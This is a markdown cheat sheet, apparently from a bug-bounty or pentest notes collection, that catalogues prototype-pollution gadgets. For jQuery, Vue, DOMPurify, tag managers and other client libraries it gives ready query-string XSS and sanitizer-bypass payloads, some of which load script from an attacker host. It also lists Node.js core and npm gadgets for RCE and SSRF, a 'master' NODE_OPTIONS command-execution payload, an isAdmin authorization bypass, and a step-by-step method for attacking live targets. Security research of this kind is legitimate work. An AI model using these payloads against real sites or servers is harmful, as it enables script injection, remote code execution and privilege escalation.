# Gadget Catalog — client & server, mapped source→gadget→sink

Pollution is inert; the **gadget** is the code that reads an inherited property and
delivers it to a sink. This file is the lookup table: fingerprint the library/version
or Node API on the target, then grab the exact property to pollute. Payloads use the
query form; translate to JSON (`{"__proto__":{…}}`) or path (`_.set`) as needed.
Legend: `‹…›` · `▸` · `⚑` · `★`. Impact codes: **XSS**, **Bypass** (sanitizer/CSP),
**RCE**, **SSRF**, **Authz**, **DoS**.

Primary corpora: [BlackFan/client-side-prototype-pollution](https://github.com/BlackFan/client-side-prototype-pollution),
[PortSwigger browser-API gadgets](https://portswigger.net/research/widespread-prototype-pollution-gadgets),
[yuske/server-side-prototype-pollution](https://github.com/yuske/server-side-prototype-pollution),
[Silent Spring](https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov).

---

## Part 1 — Client-side gadgets (→ DOM XSS / CSP bypass)

### jQuery (very common — fingerprint the exact version)

| Gadget (version) | Pollute | Sink → Impact |
|---|---|---|
| `$.get` (all) | `?__proto__[context]=<img/src/onerror=alert(1)>&__proto__[jquery]=x` | DOM build → **XSS** |
| `$.get` ≥3.0.0 | `?__proto__[url]=data:,alert(1)//&__proto__[dataType]=script&__proto__[crossDomain]=` | ajax→`globalEval` → **XSS** |
| `$.get` ≥3.0.0 (Boolean.proto) | `?__proto__[url][]=data:,alert(1)//&__proto__[dataType]=script` | ajax→eval → **XSS** |
| `$.getScript` ≥3.4.0 | `?__proto__[src][]=data:,alert(1)//` | script.src → **XSS** |
| `$.getScript` 3.0.0–3.3.1 | `?__proto__[url]=data:,alert(1)//` | script.src → **XSS** |
| `$(html)` | `?__proto__[div][0]=1&__proto__[div][1]=<img/src/onerror=alert(1)>` | `$()` parse → **XSS** |
| `$(x).attr` | `?__proto__[OnError]=alert(1)&__proto__[SRC]=fakeimg.jpg` | attr set → **XSS** |
| `$(x).off` (String.proto) | `?__proto__[preventDefault]=x&__proto__[handleObj]=x&__proto__[delegateTarget]=<img/src/onerror=alert(1)>` | innerHTML → **XSS** |
| `$(x).on/submit` | `?__proto__[handler][]=x&__proto__[selector][]=<img/src/onerror=alert(1)>&__proto__[focus]=x&__proto__[needsContext]=x` | innerHTML → **XSS** |

### lodash / utilities

| Gadget | Pollute | Sink → Impact |
|---|---|---|
| lodash `_.template` ≤4.17.15 | `?__proto__[sourceURL]=%E2%80%A8%E2%80%A9alert(1)` | generated code → **XSS** |
| lodash merge/set (the *operation*) | see `04` CVEs | the pollution *source*, not a sink |

### Frameworks / MVC

| Gadget | Pollute | Sink → Impact |
|---|---|---|
| Vue.js `v-if` | `?__proto__[v-if]=_c.constructor('alert(1)')()` | template compile → **XSS** |
| Vue.js `v-bind:class` | `?__proto__[v-bind:class]=''.constructor.constructor('alert(1)')()` | compile → **XSS** |
| Vue.js `template` | `?__proto__[template]=<script>alert(1)</script>` | render → **XSS** |
| Vue.js (attrs/script) | `?__proto__[attrs][0][name]=src&__proto__[attrs][0][value]=xxx&__proto__[xxx]=data:,alert(1)//&__proto__[is]=script` | script → **XSS** |
| Knockout.js (Array.proto) | `?__proto__[4]=a':1,[alert(1)]:1,'b&__proto__[5]=,` | binding eval → **XSS** |
| Marionette/Backbone | `?__proto__[tagName]=img&__proto__[src][]=x:&__proto__[onerror][]=alert(1)` | el build → **XSS** |
| AngularJS | expression/merge gadgets (see `../xss` CSTI) → `{{constructor.constructor('alert(1)')()}}` | `$parse` → **XSS** |

### Sanitizers (→ **Bypass**, often a CSP/"safe HTML" defeat)

| Gadget (version) | Pollute | Effect |
|---|---|---|
| DOMPurify ≤2.0.12 | `?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src` | allow `onerror`+`src` → **Bypass** |
| DOMPurify ≤2.0.12 | `?__proto__[documentMode]=9` | forces quirks parse → **Bypass** |
| sanitize-html | `?__proto__[*][]=onload` | global attr allow → **Bypass** |
| sanitize-html | `?__proto__[innerText]=<script>alert(1)</script>` | text→markup → **Bypass** |
| js-xss | `?__proto__[whiteList][img][0]=onerror&__proto__[whiteList][img][1]=src` | whitelist → **Bypass** |
| Google Closure | `?__proto__[*%20ONERROR]=1&__proto__[*%20SRC]=1` | allow attrs → **Bypass** |

### Tag managers / analytics / third-party widgets

| Gadget | Pollute | Sink → Impact |
|---|---|---|
| Google Tag Manager | `?__proto__[sequence]=alert(document.domain)-` | `eval` → **XSS** |
| GTM (vtp_enableRecaptcha) | `?__proto__[vtp_enableRecaptcha]=1&__proto__[srcdoc]=<script>alert(1)</script>` | srcdoc → **XSS** |
| GTM/GA (`q` require) | `?__proto__[q][0][0]=require&__proto__[q][0][1]=x&__proto__[q][0][2]=https://www.google-analytics.com/gtm/js?id=GTM-WXTDWH7` | loader → **XSS** |
| Google Analytics | `?__proto__[cookieName]=COOKIE%3DInjection%3B` | cookie set → **Cookie injection** |
| @analytics/google-tag-manager | `?__proto__[customScriptSrc]=//‹YOUR-HOST›/xss.js` | script.src → **XSS** |
| Segment Analytics.js | `?__proto__[script][0]=1&__proto__[script][1]=<img/src/onerror=alert(1)>` | innerHTML → **XSS** |
| Akamai Boomerang | `?__proto__[BOOMR]=1&__proto__[url]=//‹YOUR-HOST›/js.js` | script.src → **XSS** |
| Adobe Dynamic Tag Mgmt | `?__proto__[src]=data:,alert(1)//` / `?__proto__[SRC]=<img/src/onerror=alert(1)>` | script.src / innerHTML → **XSS** |
| Tealium Universal Tag | `?__proto__[attrs][src]=1&__proto__[src]=data:,alert(1)//` | script.src → **XSS** |
| Demandbase Tag | `?__proto__[Config][SiteOptimization][enabled]=1&__proto__[Config][SiteOptimization][recommendationApiURL]=//‹YOUR-HOST›/json_cors.php?` | JSONP → **XSS** |
| Pendo Agent | `?__proto__[dataHost]=‹YOUR-HOST›/js.js%23` | script.src → **XSS** |
| HubSpot Tracking | `?__proto__[test]=test` (source) | pollution source |
| Twitter Universal Tag | `?__proto__[hif][]=javascript:alert(1)` | iframe src → **XSS** (fixed) |
| Google reCAPTCHA | `?__proto__[srcdoc][]=<script>alert(1)</script>` | iframe srcdoc → **XSS** |
| hCaptcha | `?__proto__[assethost]=javascript:alert(1)//` | → **XSS** (fixed) |
| Embedly Cards | `?__proto__[onload]=alert(1)` | handler → **XSS** |
| Wistia Embedded Video | `?__proto__[innerHTML]=<img/src/onerror=alert(1)>` | innerHTML → **XSS** |
| i18next (cimode) | `?__proto__[lng]=cimode&__proto__[appendNamespaceToCIMode]=x&__proto__[nsSeparator]=<img/src/onerror=alert(1)>` | innerHTML → **XSS** |

### Micro-libraries / misc

| Gadget | Pollute | Sink → Impact |
|---|---|---|
| Zepto.js | `?__proto__[onerror]=alert(1)` / `?__proto__[html]=<img/src/onerror=alert(1)>` | handler/innerHTML → **XSS** |
| Sprint.js | `?__proto__[div][intro]=<img src onerror=alert(1)>` | innerHTML → **XSS** |
| Popper.js | `?__proto__[arrow][style]=color:red;transition:all 1s&__proto__[arrow][ontransitionend]=alert(1)` | style+handler → **XSS** |
| script.aculo.us (String.constructor) | `?x=x&x[constructor][__parseStyleElement][innerHTML]=<img/src/onerror=alert(1)>` | innerHTML → **XSS** |
| Swiftype Site Search | `?__proto__[xxx]=alert(1)` | eval → **XSS** |

### Browser-API gadgets (framework-independent — PortSwigger Research)

| Gadget | Pollute | Sink → Impact |
|---|---|---|
| `fetch` headers → reflected | `?__proto__[headers][x-username]=<img/src/onerror=alert(1)>` | echoed header → innerHTML → **XSS** |
| `fetch` body | `Object.prototype.body='foo=bar'` | injects request body → request tamper |
| `Object.defineProperty` value | `Object.prototype.value='<img src=x onerror=alert(1)>'` | assigned to "protected" prop → **XSS** |
| `Object.defineProperty` configurable | `Object.prototype.configurable=true` | re-definable prop → sandbox escape |
| `localStorage`/`sessionStorage` | `Object.prototype.foo='bar'` → `localStorage.foo` | storage-read gadget chain |
| Google Analytics `hitCallback` | pollute `hitCallback` | `setTimeout`(string) → **XSS** |

⚑ Many entries are version-bounded and some are marked Fixed upstream — re-verify
the library version on the live target before reporting.

---

## Part 2 — Server-side gadgets (Node.js → RCE / SSRF / Authz / DoS)

### Node.js core — universal gadgets (Silent Spring G1–G11 + GHunter)

| API | Pollute (property) | Trigger | Impact |
|---|---|---|---|
| `child_process.spawn/spawnSync` | `shell`, `env.NODE_OPTIONS` | app spawns a cmd | **RCE** |
| `child_process.execSync` (Linux) | `shell`, `env` | execSync call | **RCE** |
| `child_process.execSync` (Win/any) | `shell`, `input` | execSync call | **RCE** (vim/ex) |
| `child_process.exec/execFile` | `NODE_OPTIONS` | spawn | **RCE** |
| `child_process.fork` | `execArgv`, `NODE_OPTIONS` | fork a child | **RCE** |
| `spawn`/`execFile` | `argv0` (+`NODE_OPTIONS`) | spawn | **RCE** |
| `require` | `main` (+`NODE_OPTIONS`) | require a pkg w/o `main` | **RCE** (file on disk)* |
| `import` | `source` | dynamic import | ACE |
| `vm` runInContext | `contextExtensions` | compile fn in new context | overwrite globals → ACE |
| `fetch` | `method`, `body`, `referrer` | outbound fetch | request tamper / privesc |
| `fetch` | `socketPath` | outbound fetch | **SSRF** (unix socket) |
| `http`/`https` `get`/`request` | `hostname`,`headers`,`method`,`path`,`port` | outbound call | **SSRF** |
| `https` | `NODE_TLS_REJECT_UNAUTHORIZED` | TLS call | cert-check off → **SSRF** |
| `tls.connect` | `path`, `port` | TLS connect | 2nd-order **SSRF** |
| `http.Server.listen` | `backlog` | server listen | **DoS** (segfault) |
| `Worker` | `argv`, `env`, `eval` | new Worker | 2nd-order ACE / env inject |

\* `require.main` gadget fixed in Node v18.19.0; needs a known attacker-controlled
file (chain with upload/LFI).

The master command-execution payload (self-contained):
```json
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--require /proc/self/environ"}}}
```

### Template engines (→ **RCE** via render options)

| Engine (version) | Pollute | Note |
|---|---|---|
| EJS <3.1.7 | `outputFunctionName` | CVE-2022-29078; `x);<js>//` |
| EJS 2.7.4 / 3.1.9 | `client`, `escapeFunction` | eval of escape fn |
| Pug 3.0.2 | `block`, `compileDebug`, `self` | compiled code |
| Handlebars 4.5.2 | `type`, `body` | compiled code |
| lodash.template | `sourceURL`, `variable` | generated fn |
| doT | `global` (ACE), `destination` (FileIO) | |
| jade / squirrelly / ect / mote / ractive / hamlet / node-blade | engine compile opts | UoPF corpus |

### npm packages (→ **RCE/ACI**, spawn wrappers)

`cross-spawn` (`shell`,`NODE_OPTIONS`) · `coffee`/`exec`/`ping` (`shell`) ·
`play-sound`/`python-shell`/`requireg`/`teen_process`/`workerpool`/`liftoff`
(`env.NODE_OPTIONS`) · `nodemailer` (`sendmail`,`path`,`args`) · `forever-monitor`
(`command`) · `growl` (`exec`) · `gm` (`appPath`) · `download-git-repo`/`git-clone`
(`clone`,`GIT_SSH_COMMAND`) · `external-editor`/`gh-pages`/`gift`/`winreg`/`window-size`
(`shell`,`NODE_OPTIONS`) · `sonarqube-scanner` (`version`).

### npm packages (→ **LFI** / file inclusion)

`better-queue` (`store`) · `crawler` (`repo`) · `esformatter` (`plugins`) ·
`fluent-ffmpeg` (`presets`) · `hbsfy` (`p`) · `primus` (`parser`,`transformer`) ·
`require-from-string` (`prependPaths`) · `dtrace-provider` (any).

### Application frameworks

| Target | Pollute | Impact |
|---|---|---|
| Parse Server (BSON) | `evalFunctions` (then stored `$where`/fn) | **RCE** (race-gated) |
| Kibana Timelion (CVE-2019-7609) | `__proto__.env.NODE_OPTIONS=--require /proc/self/environ` | **RCE** |
| Express (http-errors/json/body-parser/qs) | `status`,`json spaces`,`content-type`,`parameterLimit`,… | detection / DoS |
| Fastify / Koa / Hapi | config/validation merge opts | authz / detection |

### Authorization / logic gadgets (→ **Authz**/privesc, easiest safe demo)

`isAdmin`, `role`, `admin`, `authenticated`, `isActive`, `canEdit`, `verified`,
`premium` — any boolean/string the app reads off an object that lacks its own copy:
```json
{"__proto__":{"isAdmin":true}}
```

---

## How to use this table

1. **Fingerprint** — grab loaded JS files + versions (client) or
   `package.json`/`package-lock.json`/`node_modules` (server, white-box) or error
   leaks/behaviour (black-box).
2. **Match a gadget** whose property the app reads unset.
3. **Pollute** with that property (translate the query form to JSON/path for the
   actual source), then **trigger** the request/UI that runs the gadget.
4. **Confirm the sink fired** (`alert`/`print` on client; `id`/DNS on server).

> Re-verify version bounds and Fixed status on the live target — this catalog spans
> years of research and upstream patches land continuously.
